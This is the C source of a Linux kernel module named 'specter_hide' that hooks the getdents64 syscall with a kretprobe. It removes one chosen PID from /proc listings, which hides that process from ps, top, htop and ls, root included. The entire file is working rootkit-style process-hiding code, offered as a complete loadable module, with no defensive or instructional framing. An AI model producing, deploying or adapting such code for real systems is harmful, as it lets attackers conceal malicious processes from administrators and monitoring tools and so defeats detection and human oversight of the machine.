// SPDX-License-Identifier: GPL-2.0
/*
 * specter_hide — hide one PID from getdents64() listings.
 *
 * Works by attaching a kretprobe to the getdents64 syscall, filtering out the
 * directory entry whose numeric name equals `hidden_pid`, and compacting the
 * returned buffer. This hides the process from `ls /proc`, `ps`, `top`, `htop`
 * and any other user-space tool that enumerates /proc via getdents64 — including
 * root. Direct access to /proc/<pid> still works if the PID is known.
 *
 * Requires Linux 5.8+ (copy_from_user_nofault/copy_to_user_nofault).
 *
 * Note on the syscall wrapper: the kernel probes `__x64_sys_getdents64` /
 * `__arm64_sys_getdents64`, whose only C argument is a pointer to the pt_regs
 * of the user-space syscall. The user buffer and length live inside that
 * pointed-to pt_regs (->si / ->dx on x86_64, ->regs[1] / ->regs[2] on arm64),
 * and caller-saved registers are clobbered by the time the kretprobe return
 * handler runs, so the entry handler captures them into per-instance data.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/ptrace.h>
#include <linux/uaccess.h>
#include <linux/slab.h>
#include <linux/string.h>
#include <linux/stddef.h>
#include <linux/version.h>

MODULE_LICENSE("GPL");
MODULE_AUTHOR("infosec-gr");
MODULE_DESCRIPTION("SPECTER S3: hide a PID from getdents64 listings");
MODULE_VERSION("1.0.0");

static ulong hidden_pid = 0;
module_param(hidden_pid, ulong, 0644);
MODULE_PARM_DESC(hidden_pid, "PID to hide from getdents64 listings (0 = disabled)");

struct linux_dirent64_local {
	u64 d_ino;
	s64 d_off;
	unsigned short d_reclen;
	unsigned char d_type;
	char d_name[];
};

#ifdef CONFIG_X86_64
#define GETDENTS_SYMBOL "__x64_sys_getdents64"
#define SYSCALL_PTREGS(regs) ((struct pt_regs *)(regs)->di)
#define SYSCALL_UBUF(sys_regs) ((void __user *)(sys_regs)->si)
#define SYSCALL_COUNT(sys_regs) ((size_t)(sys_regs)->dx)
#elif defined(CONFIG_ARM64)
#define GETDENTS_SYMBOL "__arm64_sys_getdents64"
#define SYSCALL_PTREGS(regs) ((struct pt_regs *)(regs)->regs[0])
#define SYSCALL_UBUF(sys_regs) ((void __user *)(sys_regs)->regs[1])
#define SYSCALL_COUNT(sys_regs) ((size_t)(sys_regs)->regs[2])
#else
#error "specter_hide: only x86_64 and arm64 are supported"
#endif

struct getdents_args {
	u64 ubuf;
	u64 count;
};

static int is_hidden_dirent(const char *name)
{
	unsigned long value = 0;
	const char *p;

	if (!hidden_pid || !name || !*name)
		return 0;
	for (p = name; *p; p++) {
		if (*p < '0' || *p > '9')
			return 0;
		value = value * 10 + (unsigned long)(*p - '0');
		if (value > hidden_pid)
			return 0;
	}
	return value == hidden_pid;
}

static int getdents_entry_handler(struct kretprobe_instance *ri,
				  struct pt_regs *regs)
{
	struct getdents_args *args = (struct getdents_args *)ri->data;
	struct pt_regs *sys_regs = SYSCALL_PTREGS(regs);

	args->ubuf = (u64)(unsigned long)SYSCALL_UBUF(sys_regs);
	args->count = (u64)SYSCALL_COUNT(sys_regs);
	return 0;
}

static int getdents_ret_handler(struct kretprobe_instance *ri,
				struct pt_regs *regs)
{
	const struct getdents_args *args = (const struct getdents_args *)ri->data;
	long ret = (long)regs_return_value(regs);
	void __user *ubuf;
	size_t count, offset = 0, out = 0;
	unsigned char *buf;

	if (!hidden_pid || ret <= 0)
		return 0;

	ubuf = (void __user *)(unsigned long)args->ubuf;
	count = (size_t)args->count;
	if (!ubuf || count == 0 || (size_t)ret > count || ret > (1 << 20))
		return 0;

	buf = kmalloc((size_t)ret, GFP_ATOMIC);
	if (!buf)
		return 0;
	if (copy_from_user_nofault(buf, ubuf, (size_t)ret)) {
		kfree(buf);
		return 0;
	}

	while (offset < (size_t)ret) {
		struct linux_dirent64_local *d =
			(struct linux_dirent64_local *)(buf + offset);
		size_t name_off = offsetof(struct linux_dirent64_local, d_name);

		if (d->d_reclen < name_off + 2 ||
		    offset + d->d_reclen > (size_t)ret)
			break;

		if (!is_hidden_dirent(d->d_name)) {
			if (out != offset)
				memmove(buf + out, d, d->d_reclen);
			out += d->d_reclen;
		}
		offset += d->d_reclen;
	}

	if (out != (size_t)ret &&
	    !copy_to_user_nofault(ubuf, buf, out))
		regs_set_return_value(regs, out);

	kfree(buf);
	return 0;
}

static struct kretprobe getdents_krp = {
	.handler = getdents_ret_handler,
	.entry_handler = getdents_entry_handler,
	.data_size = sizeof(struct getdents_args),
	.maxactive = 64,
};

static bool registered;

static int __init specter_hide_init(void)
{
	int ret;

	if (!hidden_pid) {
		pr_info("specter_hide: hidden_pid=0, module is a no-op\n");
		return 0;
	}

	getdents_krp.kp.symbol_name = GETDENTS_SYMBOL;
	ret = register_kretprobe(&getdents_krp);
	if (ret) {
		pr_err("specter_hide: register_kretprobe(%s) failed: %d\n",
		       GETDENTS_SYMBOL, ret);
		return ret;
	}
	registered = true;

	pr_info("specter_hide: hiding pid %lu from getdents64\n", hidden_pid);
	return 0;
}

static void __exit specter_hide_exit(void)
{
	if (registered) {
		unregister_kretprobe(&getdents_krp);
		registered = false;
	}
	pr_info("specter_hide: unloaded\n");
}

module_init(specter_hide_init);
module_exit(specter_hide_exit);
